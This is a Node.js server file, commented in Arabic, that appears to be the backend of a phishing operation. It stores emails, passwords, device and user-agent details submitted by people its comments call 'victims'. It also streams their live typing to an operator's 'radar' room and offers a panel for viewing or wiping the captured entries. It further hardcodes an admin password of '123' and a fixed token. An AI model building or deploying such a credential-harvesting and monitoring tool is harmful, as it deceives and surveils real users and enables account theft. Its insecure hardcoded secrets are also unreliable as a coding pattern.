const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const { Pool } = require('pg');
const bcrypt = require('bcrypt');
const cors = require('cors');
const bodyParser = require('body-parser');
const path = require('path');
require('dotenv').config();

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
    cors: {
        origin: "*",
        methods: ["GET", "POST"]
    }
});

const PORT = process.env.PORT || 3000;

// Middleware
app.use(cors());
app.use(bodyParser.json());
// تم إيقاف السطر التالي لمنع الوصول المباشر لملفات السيرفر الحساسة
// app.use(express.static(__dirname)); 

// تقديم الصفحة الرئيسية
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// --- إعداد قاعدة البيانات (PostgreSQL) ---
const pool = new Pool({
    connectionString: process.env.DATABASE_URL || 'postgresql://postgres:password@localhost:5432/radar_db',
    ssl: process.env.NODE_ENV === 'production' ? { rejectUnauthorized: false } : false
});

// إنشاء الجدول عند بدء التشغيل
pool.query(`
    CREATE TABLE IF NOT EXISTS entries (
        id SERIAL PRIMARY KEY,
        email TEXT NOT NULL,
        password TEXT NOT NULL,
        timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
        device TEXT,
        userAgent TEXT
    );
`).then(() => console.log('✅ Database table "entries" is ready.'))
  .catch(err => console.error('❌ Database error:', err.message));

// --- منطق الرادار اللحظي (Socket.io) ---
let activeTargets = {};

io.on('connection', (socket) => {
    // انضمام المدير للغرفة الخاصة
    socket.on('join-admin', () => {
        socket.join('admin-room');
    });

    // استقبال حدث الكتابة من الضحية
    socket.on('typing', (data) => {
        const { email } = data;
        
        if (activeTargets[socket.id]) {
            clearTimeout(activeTargets[socket.id].timeout);
        }

        // إبلاغ المدير بأن الهدف يكتب
        io.to('admin-room').emit('radar-activity', {
            id: socket.id,
            email: email || 'Unknown',
            isTyping: true
        });

        // إذا توقف عن الكتابة لمدة ثانيتين، نلغي التنبيه
        activeTargets[socket.id] = {
            timeout: setTimeout(() => {
                io.to('admin-room').emit('radar-activity', {
                    id: socket.id,
                    email: email || 'Unknown',
                    isTyping: false
                });
                delete activeTargets[socket.id];
            }, 2000)
        };
    });

    socket.on('disconnect', () => {
        if (activeTargets[socket.id]) {
            clearTimeout(activeTargets[socket.id].timeout);
            delete activeTargets[socket.id];
        }
    });
});

// --- APIs ---

// 1. حفظ بيانات تسجيل الدخول (مع التشفير)
app.post('/api/save', async (req, res) => {
    const { email, password, device, userAgent } = req.body;
    try {
        const hashedPassword = await bcrypt.hash(password, 10);
        const result = await pool.query(
            `INSERT INTO entries (email, password, device, userAgent) VALUES ($1, $2, $3, $4) RETURNING *`,
            [email, hashedPassword, device, userAgent]
        );
        const newEntry = result.rows[0];
        io.to('admin-room').emit('new-entry', newEntry); // إشعار فوري
        res.json({ message: 'Saved successfully', id: newEntry.id });
    } catch (err) {
        res.status(500).json({ error: 'Database error' });
    }
});

// 2. تسجيل دخول المدير
app.post('/api/admin/login', (req, res) => {
    const { username, password } = req.body;
    if ((username === 'admin' || username === 'مدير') && password === '123') {
        res.json({ success: true, token: 'admin-secret-token-123' });
    } else {
        res.status(401).json({ success: false, message: 'Invalid credentials' });
    }
});

// 3. جلب جميع البيانات (محمية)
app.get('/api/data', async (req, res) => {
    if (req.headers.authorization !== 'Bearer admin-secret-token-123') return res.status(403).json({ error: 'Unauthorized' });
    try {
        const result = await pool.query("SELECT * FROM entries ORDER BY id DESC");
        res.json(result.rows);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// 4. مسح جميع البيانات (محمية)
app.delete('/api/data', async (req, res) => {
    if (req.headers.authorization !== 'Bearer admin-secret-token-123') return res.status(403).json({ error: 'Unauthorized' });
    try {
        await pool.query("DELETE FROM entries");
        io.to('admin-room').emit('clear-data');
        res.json({ message: 'All data deleted' });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// تشغيل السيرفر
server.listen(PORT, () => {
    console.log(`
    🚀 Server is running on port ${PORT}
    🗄️  Database: PostgreSQL
    `);
});